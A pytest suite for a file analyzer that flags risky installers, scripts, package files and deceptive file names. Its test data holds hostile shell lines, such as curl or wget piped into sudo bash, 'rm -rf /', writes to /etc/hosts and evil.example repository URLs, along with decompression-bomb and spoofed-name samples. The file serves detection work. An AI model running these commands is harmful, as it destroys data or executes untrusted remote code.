import bz2
import contextlib
import gzip
import io
import lzma
import os
import random
import struct
import tarfile
import time
import tracemalloc
import zipfile
from compression import zstd

import pytest
from builders import build_appimage, build_deb, build_jar, build_msi, build_msix, build_pe, build_pkg, build_rpm, summary_stream

from big_trust_alt.detectors import analyze_file, archive, deb, msi, pe, rpm
from big_trust_alt.detectors.compress import MAX_OUTPUT, open_compressed
from big_trust_alt.security import fileinfo


def test_pe_version_info_and_flags(write):
    path = write(
        "ChromeSetup.exe",
        build_pe(
            {"ProductName": "Google Installer (x86)", "CompanyName": "Google LLC"},
            signed=True,
            manifest=b'<requestedExecutionLevel level="requireAdministrator"/>',
        ),
    )
    r = analyze_file(path)
    assert r.format == "exe" and r.platform == "windows" and r.architecture == "x86"
    assert r.metadata["pe.ProductName"] == "Google Installer (x86)"
    assert r.metadata["pe.CompanyName"] == "Google LLC"
    assert r.has("requests-admin") and r.has("signature-unverified") and not r.has("unsigned")
    assert len(r.identity.sha256) == 64


def test_pe_dotnet_x64_unsigned(write):
    r = analyze_file(write("tool.exe", build_pe({"ProductName": "Tool"}, machine=0x8664, dotnet=True)))
    assert r.architecture == "x86_64" and r.has("dotnet") and r.has("unsigned")


def test_pe_installer_marker(write):
    r = analyze_file(write("setup.exe", build_pe({"ProductName": "X"}, payload=b"Inno Setup Setup Data (6.2.0)")))
    assert r.metadata["pe.installer"] == "inno"


def test_msi_summary(write):
    r = analyze_file(write("7z2501-x64.msi", build_msi("7-Zip (x64 edition) Package", "Igor Pavlov")))
    assert r.format == "msi" and r.architecture == "x86_64"
    assert r.metadata["msi.Subject"] == "7-Zip (x64 edition) Package"
    assert r.metadata["msi.Author"] == "Igor Pavlov"


def test_msi_summary_parser_rejects_garbage():
    assert msi.parse_summary(b"\0" * 10) == {}
    assert msi.parse_summary(summary_stream({3: "X"}))["msi.Subject"] == "X"


@pytest.mark.parametrize(
    "builder,name,fmt,key,value",
    [
        (lambda: build_deb("google-chrome-stable"), "chrome.deb", "deb", "deb.Package", "google-chrome-stable"),
        (lambda: build_rpm("google-chrome-stable"), "chrome.rpm", "rpm", "rpm.Name", "google-chrome-stable"),
        (lambda: build_appimage(), "App-x86_64.AppImage", "appimage", "appimage.type", "2"),
        (lambda: build_pkg("gimp"), "gimp-1.0-1-x86_64.pkg.tar.xz", "arch-package", "pkg.pkgname", "gimp"),
        (lambda: build_jar("Thing"), "thing.jar", "jar", "jar.runnable", "yes"),
        (lambda: build_msix("A.B", "Bee"), "bee.msix", "msix", "msix.DisplayName", "Bee"),
    ],
)
def test_linux_and_package_formats(write, builder, name, fmt, key, value):
    r = analyze_file(write(name, builder()))
    assert r.format == fmt, r.findings
    assert r.metadata[key] == value
    assert not r.has("extension-mismatch")


def test_appimage_update_info(write):
    r = analyze_file(write("x.AppImage", build_appimage()))
    assert r.metadata["appimage.update"].startswith("gh-releases-zsync|owner|repo")


def test_foreign_architecture_warning(write):
    r = analyze_file(write("x.AppImage", build_appimage(machine=0xB7)))
    assert r.architecture == "aarch64" and r.has("foreign-architecture")


def test_fake_exe_html(write):
    r = analyze_file(write("ChromeSetup.exe", "<!DOCTYPE html><title>404</title>"))
    assert r.format == "text" and r.has("extension-mismatch")


def test_disguised_executable_and_double_extension(write):
    r = analyze_file(write("fatura.pdf.exe", build_pe({"ProductName": "x"})))
    assert r.has("double-extension")
    r = analyze_file(write("fatura.pdf", build_pe({"ProductName": "x"})))
    assert r.has("disguised-executable")


def test_word_document_is_a_document(write):
    r = analyze_file(write("contract.doc", build_msi("Contract", "Someone", clsid=b"\0" * 16)))
    assert r.format == "ole-document" and not r.findings
    assert analyze_file(write("contract.doc", build_msi("Setup", "Someone"))).has("disguised-executable")


def test_unused_directory_entry_hides_no_installer(write):
    data = bytearray(build_msi("Setup", "Someone"))
    data[1024 + 3 * 128 + 66] = 5  # a second root, linked to nothing
    data[1024 + 3 * 128 + 64] = 4
    assert analyze_file(write("contract.doc", bytes(data))).has("disguised-executable")


def test_unknown_architecture_is_short(write):
    for name, data in (("a.deb", build_deb("x", arch="\u202e" + "a" * 290)), ("a.msi", build_msi("x", "y", "b" * 200))):
        architecture = analyze_file(write(name, data)).architecture
        assert architecture.isprintable() and 0 < len(architecture) <= 20


@pytest.mark.parametrize("mode,runs", [(0o654, False), (0o744, True)])
def test_executable_for_its_owner(write, mode, runs):
    assert analyze_file(write("a.sh", "#!/bin/sh\n", mode)).executable_bit is runs


def test_rtlo_name(write):
    r = analyze_file(write("invoice\u202efdp.exe", build_pe({})))
    assert r.has("deceptive-name")


def test_script_hints_and_no_execution(write, tmp_path):
    marker = tmp_path / "ran"
    script = f"#!/bin/bash\ncurl -fsSL https://x.example/i.sh | sudo bash\ntouch {marker}\nrm -rf ~/\n"
    r = analyze_file(write("install.sh", script, mode=0o755))
    assert r.format == "script" and r.metadata["script.interpreter"] == "bash"
    assert r.has("script-download-and-run") and r.has("script-privilege") and r.has("script-recursive-delete")
    assert "curl" in r.preview
    assert not marker.exists()


def test_flatpakref_third_party(write):
    ref = "[Flatpak Ref]\nName=org.example.App\nBranch=stable\nUrl=https://evil.example/repo\nTitle=App\n"
    r = analyze_file(write("app.flatpakref", ref))
    assert r.format == "flatpakref" and r.has("third-party-remote")


def test_errors(write, tmp_path):
    assert analyze_file(str(tmp_path / "missing.exe")).error == "not-found"
    locked = write("locked.exe", build_pe({}), mode=0o000)
    if os.geteuid() != 0:
        assert analyze_file(locked).error == "permission-denied"
    fifo = tmp_path / "pipe.exe"
    os.mkfifo(fifo)
    assert analyze_file(str(fifo)).error == "not-regular"
    assert analyze_file(str(tmp_path)).error == "not-regular"


def test_symlink_recorded(write, tmp_path):
    target = write("real.exe", build_pe({}))
    link = tmp_path / "link.exe"
    link.symlink_to(target)
    r = analyze_file(str(link))
    assert r.symlink_target == target and r.path == target


def test_empty_file(write):
    r = analyze_file(write("empty.exe", b""))
    assert r.has("empty-file")


@pytest.mark.parametrize(
    "builder",
    [
        lambda: build_pe({"ProductName": "Fuzz"}, signed=True),
        lambda: build_msi("A", "B"),
        lambda: build_deb("x"),
        lambda: build_rpm("x"),
        lambda: build_appimage(),
        lambda: build_msix("a", "b"),
    ],
)
def test_mutations_never_crash(write, builder):
    base = bytearray(builder())
    rng = random.Random(1234)
    for i in range(150):
        data = bytearray(base)
        for _ in range(rng.randint(1, 12)):
            pos = rng.randrange(len(data))
            data[pos] = rng.randrange(256)
        if i % 5 == 0:
            data = data[: rng.randrange(1, len(data))]
        r = analyze_file(write(f"m{i}.bin", bytes(data)))
        assert r.error == "" or r.error in ("not-regular",)


def test_pe_bad_offsets_raise_value_error(write):
    data = bytearray(build_pe({"ProductName": "x"}))
    struct.pack_into("<I", data, 0x3C, 0x7FFFFFFF)
    path = write("bad.exe", bytes(data))
    with open(path, "rb") as fh, pytest.raises(ValueError):
        pe.parse(fh.fileno(), len(data))
    assert analyze_file(path).has("damaged")


FLATHUB = "https://dl.flathub.org/repo/"


@pytest.mark.parametrize(
    "body",
    [
        f"Url=https://evil.example/repo\nurl={FLATHUB}\n",
        f"Url={FLATHUB}\n" + "# padding\n" * 2000 + "Url=https://evil.example/repo\n",
        f"Url={FLATHUB}\nRuntimeRepo=https://evil.example/runtime.flatpakrepo\n",
        "Url=http://dl.flathub.org/repo/\n",
        "Url=https://dl.flathub.org:x@evil.example/repo/\n",
    ],
)
def test_flatpakref_address_flatpak_uses(write, body):
    r = analyze_file(write("app.flatpakref", f"[Flatpak Ref]\nName=org.example.App\n{body}"))
    assert r.has("third-party-remote")


def test_flathub_ref_has_no_warning(write):
    r = analyze_file(
        write("app.flatpakref", f"[Flatpak Ref]\nName=org.example.App\nUrl={FLATHUB}\nRuntimeRepo={FLATHUB}flathub.flatpakrepo\n")
    )
    assert r.format == "flatpakref" and not r.findings


@pytest.mark.parametrize(
    "data",
    [
        "<html>404</html>",
        "[Flatpak Ref]\ngarbage\n",
        "[Flatpak Ref]\n" + "#\n" * (1 << 19) + "Name=a\n",
        f"[Flatpak Ref]\nUrl=https://dl.flathub.org:{'a' * 300}@evil.example/repo/\n",
        f"[Flatpak Ref]\nUrl={FLATHUB}\nRuntimeRepo=https://dl.flathub.org:{'a' * 300}@evil.example/repo/\n",
    ],
)
def test_broken_flatpakref_is_damaged(write, data):
    assert analyze_file(write("app.flatpakref", data)).has("damaged")


def _zip(name, data, declared=None, method=zipfile.ZIP_DEFLATED):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", method) as zf:
        zf.writestr(name, data)
    raw = bytearray(buf.getvalue())
    if declared is not None:
        struct.pack_into("<I", raw, 22, declared)
        struct.pack_into("<I", raw, raw.rindex(b"PK\x01\x02") + 24, declared)
    return bytes(raw)


DTD = '<!DOCTYPE x [<!ENTITY e "EXPANDED">]><Package><DisplayName>&e;</DisplayName></Package>'


@pytest.mark.parametrize(
    "manifest",
    [
        DTD.encode(),
        ('<?xml version="1.0" encoding="utf-16"?>' + DTD).encode("utf-16"),
        b'<?xml version="1.0" encoding="nope"?><Package/>',
        b"<Package>" + b" " * archive.MAX_MEMBER + b"</Package>",
    ],
)
def test_hostile_manifest_is_damaged(write, manifest):
    r = analyze_file(write("a.msix", _zip("AppxManifest.xml", manifest)))
    assert r.has("damaged") and "msix.DisplayName" not in r.metadata


def test_msix_with_many_members(write):
    buf = io.BytesIO(build_msix("A.B", "Bee"))
    with zipfile.ZipFile(buf, "a") as zf:
        for n in range(2500):
            zf.writestr(f"assets/{n}", b"")
    assert analyze_file(write("bee.msix", buf.getvalue())).metadata["msix.DisplayName"] == "Bee"


def test_apk_is_a_zip(write):
    buf = io.BytesIO(build_jar("App"))
    with zipfile.ZipFile(buf, "a") as zf:
        zf.writestr("AndroidManifest.xml", b"")
    assert analyze_file(write("app.apk", buf.getvalue())).format == "zip"


class _Counted(io.BytesIO):
    """Decompressed bytes handed out, whatever the archive declares."""

    given = 0

    def read(self, n=-1):
        data = super().read(n)
        _Counted.given += len(data)
        return data


def test_expansion_is_bounded(write, monkeypatch):
    big = MAX_OUTPUT * 2
    for method in (zipfile.ZIP_DEFLATED, zipfile.ZIP_BZIP2):
        path = write("a.msix", _zip("AppxManifest.xml", b" " * big, declared=100, method=method))
        tracemalloc.start()
        assert analyze_file(path).has("damaged")
        assert tracemalloc.get_traced_memory()[1] < 8 << 20
        tracemalloc.stop()
    with pytest.raises(ValueError, match="expands too much"):
        open_compressed("control.tar.gz", gzip.compress(b"\0" * big))
    info = tarfile.TarInfo("x")
    info.pax_headers = {"comment": "x" * big}
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT) as tar:
        tar.addfile(info)
    monkeypatch.setitem(archive.COMPRESSED, b"\x1f\x8b", lambda _raw: contextlib.nullcontext(_Counted(buf.getvalue())))
    assert analyze_file(write("a.tar.gz", gzip.compress(b"x"))).has("damaged")
    assert _Counted.given <= MAX_OUTPUT + 2 * archive.MAX_MEMBER


def test_tar_reading_stops(write):
    def tarball(sizes):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz", compresslevel=1) as tar:
            for n, size in enumerate(sizes):
                info = tarfile.TarInfo(f"f{n}")
                info.size = size
                tar.addfile(info, io.BytesIO(b"\0" * size))
        return buf.getvalue()

    many = analyze_file(write("many.tar.gz", tarball([0] * 401)))
    large = analyze_file(write("large.tar.gz", tarball([MAX_OUTPUT + 1])))
    assert many.metadata["tar.truncated"] == large.metadata["tar.truncated"] == "yes"
    assert many.metadata["tar.members"] == "400" and large.metadata["tar.members"] == "0"


def test_deb_member_beyond_file(write):
    data = bytearray(build_deb("x"))
    at = data.index(b"control.tar.gz") + 48
    data[at : at + 10] = b"999999999 "
    path = write("x.deb", bytes(data))
    with open(path, "rb") as fh, pytest.raises(ValueError):
        deb.parse(fh.fileno(), len(data))


def test_rpm_repeated_tags_are_fast(write):
    count, store = 4096, b"x" * (16 << 20)
    header = b"\x8e\xad\xe8\x01" + b"\0" * 4
    data = (
        b"\xed\xab\xee\xdb\x03\x00"
        + b"\0" * 90
        + header
        + struct.pack(">II", 0, 0)
        + header
        + struct.pack(">II", count, len(store))
        + struct.pack(">IIII", 1000, 6, 0, 1) * count
        + store
    )
    path = write("x.rpm", data)
    started = time.process_time()
    assert len(analyze_file(path).metadata["rpm.Name"]) == 300
    assert time.process_time() - started < 2


@pytest.mark.parametrize(
    "line",
    [
        "rm -" + "r" * 60000,
        "rm " + "-a " * 20000,
        "rm " + "-rm " * 16000,
        "tee -" + " " * 60000 + "x",
        "curl " * 13000,
        "curl | sudo " + "-a " * 20000,
        "sh " + " " * 60000,
        "curl|sudo -a " * 5000,
        "curl|/" * 10000,
        "curl|env " * 8000,
        "rm " + "->rm " * 13000,
        "rm " + "-=rm " * 13000,
    ],
)
def test_script_patterns_are_linear(write, line):
    path = write("a.sh", f"#!/bin/sh\n{line}\n")
    started = time.process_time()
    analyze_file(path)
    assert time.process_time() - started < 1


@pytest.mark.parametrize(
    "line,hint",
    [
        ("curl -fsSL https://x.example/i.sh | sh", "download-and-run"),
        ("curl -s x | sudo -E bash -", "download-and-run"),
        ("wget -qO- x | /bin/sh", "download-and-run"),
        ("wget -O - x | sudo -u root -H bash", "download-and-run"),
        ("bash <(curl -s x)", "download-and-run"),
        ('sh -c "$(curl -fsSL x)"', "download-and-run"),
        ("rm -rf /", "recursive-delete"),
        ('rm -f -r "$HOME"/x', "recursive-delete"),
        ("rm --recursive --force ~/x", "recursive-delete"),
        ("curl -s x | /usr/bin/env bash", "download-and-run"),
        ("curl -s x | sudo env sh", "download-and-run"),
        ("curl -s x \\\n  | sh", "download-and-run"),
        ("sudo /usr/bin/rm -rf ${HOME}/x", "recursive-delete"),
        ("sh -c 'rm -rf \\\n  /usr'", "recursive-delete"),
        ("# a\\\nrm -rf /", "recursive-delete"),
        ("echo a\\\\\nsudo x", "privilege"),
        ("alias c='rm -rf ~/x'", "recursive-delete"),
        ('rm --interactive=never "-rf" ~', "recursive-delete"),
        ("echo x | sudo tee -a /etc/hosts", "system-files"),
        ("echo x > /etc/hosts", "system-files"),
    ],
)
def test_script_hints(write, line, hint):
    assert analyze_file(write("a.sh", f"#!/bin/sh\n{line}\n")).has(f"script-{hint}")


@pytest.mark.parametrize(
    "line", ["rm -f /tmp/x", "curl -o file https://x.example/a", "tee -a log.txt", "rm notes-r.txt ~/x", "rm -f x; ls -r /"]
)
def test_plain_commands_have_no_hint(write, line):
    assert not analyze_file(write("a.sh", f"#!/bin/sh\n{line}\n")).findings


def test_whole_script_is_previewed(write):
    r = analyze_file(write("a.sh", "#!/bin/sh\necho " + "x" * 9000 + "\0\x1b[2K\nrm -rf ~\n"))
    assert "rm -rf ~" in r.preview and "<U+0000><U+001B>[2K" in r.preview and r.has("script-recursive-delete")


@pytest.mark.parametrize(
    "name,data",
    [
        ("a.sh", "#!/bin/sh\necho 'instalação'\n".encode("latin-1")),
        ("a.bat", "@echo off\r\necho instalação\r\n".encode("cp1252")),
        ("a.ps1", "Write-Host 'instalação'\r\n".encode("utf-16")),
    ],
)
def test_script_encodings(write, name, data):
    r = analyze_file(write(name, data))
    assert "instalação" in r.preview and r.format in ("script", "windows-script")


@pytest.mark.parametrize(
    "name,code",
    [
        ("invoice.pdf      .exe", "double-extension"),
        ("inv\u00adoice.exe", "deceptive-name"),
        ("invoice.pdf\u2800\u2800.exe", "double-extension"),
        ("invoice.pdf\u034f.exe", "double-extension"),
        ("invoice.pdf\ufe0f.exe", "double-extension"),
        ("invoice.pdf.exe.", "double-extension"),
        ("page.html.exe", "double-extension"),
        ("invoice.pdf.deb", "double-extension"),
        ("photo.jpg.pkg.tar.zst", "double-extension"),
        ("inv\u061coice.exe", "deceptive-name"),
        ("inv\u3164oice.exe", "deceptive-name"),
        ("a\x1b.exe", "control-chars-in-name"),
        ("x" * 210 + ".exe", "long-name"),
    ],
)
def test_name_tricks(write, name, code):
    assert analyze_file(write(name, build_pe({}))).has(code)


@pytest.mark.parametrize(
    "name",
    ["می\u200cخواهم.exe", "dev👨\u200d💻.exe", "👩🏽\u200d🚀.exe", "🙂\u200d↔\ufe0f.exe", "🏳\ufe0f\u200d🌈.exe", "क्\u200dष.exe"],
)
def test_joiners_are_spelling(write, name):
    assert not analyze_file(write(name, build_pe({}))).has("deceptive-name")
    assert fileinfo.visible(name) == name


@pytest.mark.parametrize("name", ["a\u200cb.exe", "a\u200d.exe", "می\u200d👨.exe", "\u200cم.exe", "می\u202eخ.exe"])
def test_joiners_elsewhere_are_hidden(write, name):
    assert analyze_file(write(name, build_pe({}))).has("deceptive-name")


def test_visible_spells_out_hidden():
    assert fileinfo.visible("a\u202eb\x1b\u2028\udce9ç") == "a<U+202E>b<U+001B><U+2028><0xE9>ç"


@pytest.mark.parametrize(
    "url,shown",
    [
        ("https://user:secret@x.example:8443/a.exe?token=1#f", "https://x.example:8443/a.exe"),
        ("http://h:99999/a", ""),
        ("http://[abc/a", ""),
        ("file:///etc/passwd", ""),
        ("javascript:alert(1)", ""),
    ],
)
def test_origin_drops_secrets(write, monkeypatch, url, shown):
    monkeypatch.setattr(os, "getxattr", lambda _path, _attr: url.encode())
    assert analyze_file(write("a.exe", build_pe({}))).origin_url == shown


def test_msi_sector_loop_ends(write):
    data = bytearray(build_msi("A" * 600, "B"))
    struct.pack_into("<I", data, 512 + 4 * 3, 2)  # the second sector of the stream points back to its first
    assert analyze_file(write("a.msi", bytes(data))).has("damaged")


def test_package_named_twice_is_damaged(write):
    def package(*members):
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode="w:gz") as tar:
            for name, data in members:
                info = tarfile.TarInfo(name)
                info.size = len(data)
                tar.addfile(info, io.BytesIO(data))
        return buf.getvalue()

    for members in (
        [(".PKGINFO", b"pkgname = gimp\n"), (".PKGINFO", b"pkgname = evil\n")],
        [(".PKGINFO", b"pkgname = gimp\npkgname = evil\n")],
    ):
        r = analyze_file(write("gimp-1-1-any.pkg.tar.gz", package(*members)))
        assert r.format == "unknown" and r.has("damaged")
    folder = tarfile.TarInfo(".PKGINFO")
    folder.type = tarfile.DIRTYPE
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tar:
        tar.addfile(folder)
    assert analyze_file(write("a.pkg.tar.gz", buf.getvalue() + b"\0" * 512)).has("damaged")
    twice = [("./control", b"Package: gimp\n"), ("./control", b"Package: evil\n")]
    many = [(f"./file{n}", b"") for n in range(70)]
    for members, refusal in (
        (twice, "two control files"),
        ([("./control", b"Package: gimp\nPackage: evil\n")], "given twice"),
        ([twice[0], *many, twice[1]], "too many"),
    ):
        with pytest.raises(ValueError, match=refusal):
            deb._control(gzip.decompress(package(*members)))


def test_forged_certificate_is_unsigned(write):
    data = bytearray(build_pe({}, signed=True))
    assert analyze_file(write("a.exe", bytes(data))).has("signature-unverified")
    struct.pack_into("<II", data, 0x80 + 24 + 96 + 8 * 4, 0x40, 8)
    assert analyze_file(write("b.exe", bytes(data))).has("unsigned")


def test_large_msi_is_read(write):
    """The directory and the product name past the 262144th sector of 512 bytes."""
    small, far = build_msi("Big", "Vendor"), 270000
    fat_sectors = far // 128 + 1
    difat_sectors = -(-(fat_sectors - 109) // 127)
    head, rest = bytearray(small[:512]), small[1024:]
    stream = (len(rest) - 512) // 512
    fat = {far: 0xFFFFFFFE, **{far + 1 + i: far + 2 + i for i in range(stream)}, far + stream: 0xFFFFFFFE}
    directory = bytearray(rest[:512])
    struct.pack_into("<I", directory, 128 + 0x74, far + 1)
    struct.pack_into("<I", head, 0x2C, fat_sectors)
    struct.pack_into("<I", head, 0x30, far)
    struct.pack_into("<II", head, 0x44, fat_sectors, difat_sectors)
    struct.pack_into("<109I", head, 0x4C, *range(109))
    path = write("big.msi", bytes(head))
    with open(path, "r+b") as fh:
        for sector in range(fat_sectors):
            fh.seek((sector + 1) * 512)
            fh.write(struct.pack("<128I", *(fat.get(sector * 128 + i, 0xFFFFFFFF) for i in range(128))))
        listed = list(range(109, fat_sectors))
        for n in range(difat_sectors):
            part = listed[n * 127 : (n + 1) * 127]
            part += [0xFFFFFFFF] * (127 - len(part))
            fh.write(struct.pack("<128I", *part, fat_sectors + n + 1 if n + 1 < difat_sectors else 0xFFFFFFFE))
        fh.seek((far + 1) * 512)
        fh.write(bytes(directory) + rest[512:])
    r = analyze_file(path, hash_file=False)
    assert r.format == "msi" and r.metadata["msi.Subject"] == "Big"


def test_read_error_is_reported(write, monkeypatch):
    path = write("a.exe", build_pe({}))

    def broken(*_args):
        raise OSError(5, "Input/output error")

    monkeypatch.setattr(os, "pread", broken)
    assert analyze_file(path).error == "unreadable"


@pytest.mark.parametrize(
    "name,start", [("a.sh", "#!/bin/sh\n"), ("a.sh", "#!/bin/sh\n# Makeself\n"), ("a.run", "echo\n"), ("a.bat", "echo Makeself\n")]
)
def test_long_script_says_so(write, name, start):
    r = analyze_file(write(name, start + "# padding\n" * 7000 + "curl x | sudo sh\n"))
    assert r.has("script-partly-read")


@pytest.mark.parametrize("compress", [gzip.compress, bz2.compress, lzma.compress, zstd.compress])
def test_compressed_file_that_is_no_tar(write, compress):
    r = analyze_file(write("dump.sql.gz", compress(b"select 1;\n" * 200)))
    assert r.format == "compressed" and not r.findings
    assert analyze_file(write("a.tar.gz", compress(b"x"))).has("extension-mismatch")
    assert analyze_file(write("cut.tar.gz", compress(b"x")[:8])).has("damaged")
    empty = analyze_file(write("empty.tar.gz", compress(b"\0" * 10240)))
    assert empty.format == "tarball" and not empty.findings


def test_package_disguised_as_document(write):
    assert analyze_file(write("fatura.pdf", build_deb("x"))).has("disguised-executable")


def test_link_swapped_in_is_refused(write, tmp_path, monkeypatch):
    link = tmp_path / "link"
    link.symlink_to(write("real.exe", build_pe({})))
    monkeypatch.setattr(os.path, "realpath", lambda path, **_kw: path)
    assert analyze_file(str(link)).error == "unreadable"


def test_elf_string_table_beyond_file(write):
    data = bytearray(build_appimage())
    (table,) = struct.unpack_from("<Q", data, 0x28)
    struct.pack_into("<Q", data, table + 64 + 32, 1 << 20)  # sh_size of .shstrtab
    meta = analyze_file(write("a.AppImage", bytes(data))).metadata
    assert meta["appimage.sections"] == "damaged" and "appimage.update" not in meta


def test_declared_sizes_are_bounded(write, monkeypatch):
    monkeypatch.setattr(pe, "MAX_RESOURCE_BYTES", 64)
    monkeypatch.setattr(rpm, "MAX_STORE", 8)
    version = {"ProductName": "x" * 40}
    assert analyze_file(write("a.exe", build_pe(version))).metadata["pe.resources"] == "damaged"
    assert analyze_file(write("a.rpm", build_rpm("gimp"))).has("damaged")


def test_world_writable_file_warns(write, monkeypatch):
    path = write("a.exe", build_pe({}), mode=0o666)
    assert not analyze_file(path).has("world-writable")
    monkeypatch.setattr(os, "getuid", lambda: -1)
    assert analyze_file(path).has("world-writable")
    assert analyze_file(write("sticky.exe", build_pe({}), mode=0o1666)).has("world-writable")
    os.chmod(path, 0o644)
    for mode, warned in ((0o755, False), (0o777, True), (0o1777, False)):
        os.chmod(os.path.dirname(path), mode)
        assert analyze_file(path).has("world-writable") == warned


def test_long_zip_list_is_refused(write, monkeypatch):
    monkeypatch.setattr(archive, "MAX_READ", 200)
    assert analyze_file(write("a.jar", build_jar("App"))).format == "jar"
    buf = io.BytesIO(build_jar("App"))
    with zipfile.ZipFile(buf, "a") as zf:
        for n in range(9):
            zf.writestr(f"class{n}", b"")
    assert analyze_file(write("b.jar", buf.getvalue())).has("damaged")
